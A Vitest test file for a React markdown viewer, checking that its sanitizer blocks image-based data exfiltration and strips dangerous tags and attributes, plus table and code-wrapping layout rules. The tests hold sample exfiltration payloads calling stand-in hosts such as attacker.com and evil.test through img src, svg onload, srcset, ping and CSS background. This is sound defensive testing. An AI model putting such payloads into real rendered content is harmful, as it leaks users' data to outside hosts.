// @vitest-environment jsdom
import * as React from 'react';
import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import path from 'node:path';
import { cleanup, render } from '@testing-library/react';
import { afterEach, describe, expect, it } from 'vitest';
import { UIMarkdownViewer, sanitizeUIMarkdown } from './UIMarkdownViewer.js';

afterEach(() => {
  cleanup();
});

describe('UIMarkdownViewer — zero-click markdown image exfiltration defense', () => {
  it('renders ZERO <img> tags for external markdown images by default and converts them to links', () => {
    const html = sanitizeUIMarkdown('![tracker](https://attacker.com/?d=SECRET)');
    expect(html.toLowerCase()).not.toContain('<img');
    expect(html).toContain('href="https://attacker.com/?d=SECRET"');
    expect(html).toContain('rel="noopener noreferrer"');
    expect(html).toContain('[Image: tracker]');
  });

  it('renders ZERO <img> tags for raw HTML external <img> tags by default', () => {
    const html = sanitizeUIMarkdown('<img src="https://attacker.com/leak?x=1" alt="raw" />');
    expect(html.toLowerCase()).not.toContain('<img');
    expect(html).toContain('href="https://attacker.com/leak?x=1"');
    expect(html).toContain('[Image: raw]');
  });

  it('preserves same-origin images with referrerpolicy="no-referrer"', () => {
    const html = sanitizeUIMarkdown('![logo](/assets/logo.png)');
    expect(html).toContain('<img');
    expect(html).toContain('src="/assets/logo.png"');
    expect(html).toContain('referrerpolicy="no-referrer"');
  });

  it('allows external images only when allowExternalImages is true with no-referrer', () => {
    const html = sanitizeUIMarkdown('![ext](https://cdn.example.com/a.png)', true);
    expect(html).toContain('<img');
    expect(html).toContain('src="https://cdn.example.com/a.png"');
    expect(html).toContain('referrerpolicy="no-referrer"');
  });

  it('strips dangerous tags (svg, math, iframe, object, embed, form, input, style)', () => {
    const html = sanitizeUIMarkdown(
      '<svg onload="alert(1)"></svg><math></math><iframe src="https://evil.test"></iframe><style>body{display:none}</style><form><input /></form><object></object><embed />safe',
    );
    for (const tag of ['<svg', '<math', '<iframe', '<object', '<embed', '<form', '<input', '<style']) {
      expect(html.toLowerCase()).not.toContain(tag);
    }
    expect(html).toContain('safe');
  });

  it('strips media tags and exfiltration attributes (style, srcset, poster, ping, background)', () => {
    const html = sanitizeUIMarkdown(
      '<video poster="https://evil.test/p.png"><source src="https://evil.test/v.mp4" /><track src="https://evil.test/t.vtt" /></video>' +
      '<audio src="https://evil.test/a.mp3"></audio>' +
      '<picture><source srcset="https://evil.test/s.png" /></picture>' +
      '<div style="background:url(https://evil.test/css)" background="https://evil.test/bg">x</div>' +
      '<a href="https://example.com" ping="https://evil.test/ping">link</a>',
    );
    for (const forbidden of ['<video', '<audio', '<source', '<track', '<picture', 'srcset=', 'poster=', 'ping=', 'background=', 'style=']) {
      expect(html.toLowerCase()).not.toContain(forbidden);
    }
    expect(html).not.toContain('evil.test');
    expect(html).toContain('link');
  });
});

describe('UIMarkdownViewer — horizontal overflow protection', () => {
  it('wraps markdown tables in .kb-md-table-wrap for horizontal scrolling', () => {
    const html = sanitizeUIMarkdown('| Col A | Col B |\n| --- | --- |\n| val1 | val2 |');
    expect(html).toContain('<div class="kb-md-table-wrap"><table>');
    expect(html).toContain('</table></div>');
  });

  it('constrains the root container and renders long unbroken inline code tokens intact', () => {
    const longToken = `http://127.0.0.1:47822/media/${'a'.repeat(300)}`;
    const { container } = render(<UIMarkdownViewer content={`URL: \`${longToken}\``} />);
    const root = container.firstElementChild as HTMLElement | null;
    expect(root).not.toBeNull();
    expect(root?.style.minWidth).toBe('0');
    expect(root?.style.maxWidth).toBe('100%');
    const codeEl = container.querySelector('.kb-md code');
    expect(codeEl?.textContent).toBe(longToken);
  });

  it('enforces wrapping rules for .md, inline code, pre code, and table wrappers in CSS', () => {
    const cssPath = path.resolve(path.dirname(fileURLToPath(import.meta.url)), 'UIMarkdownViewer.module.css');
    const css = readFileSync(cssPath, 'utf8');
    expect(css).toMatch(/\.md\s*\{[^}]*min-width:\s*0;[^}]*max-width:\s*100%;[^}]*overflow-wrap:\s*anywhere;/s);
    expect(css).toMatch(/\.md code\s*\{[^}]*overflow-wrap:\s*anywhere;[^}]*word-break:\s*break-word;/s);
    expect(css).toMatch(/\.md pre code\s*\{[^}]*overflow-wrap:\s*normal;[^}]*word-break:\s*normal;[^}]*white-space:\s*pre;/s);
    expect(css).toMatch(/\.md :global\(\.kb-md-table-wrap\)\s*\{[^}]*max-width:\s*100%;[^}]*overflow-x:\s*auto;/s);
  });
});
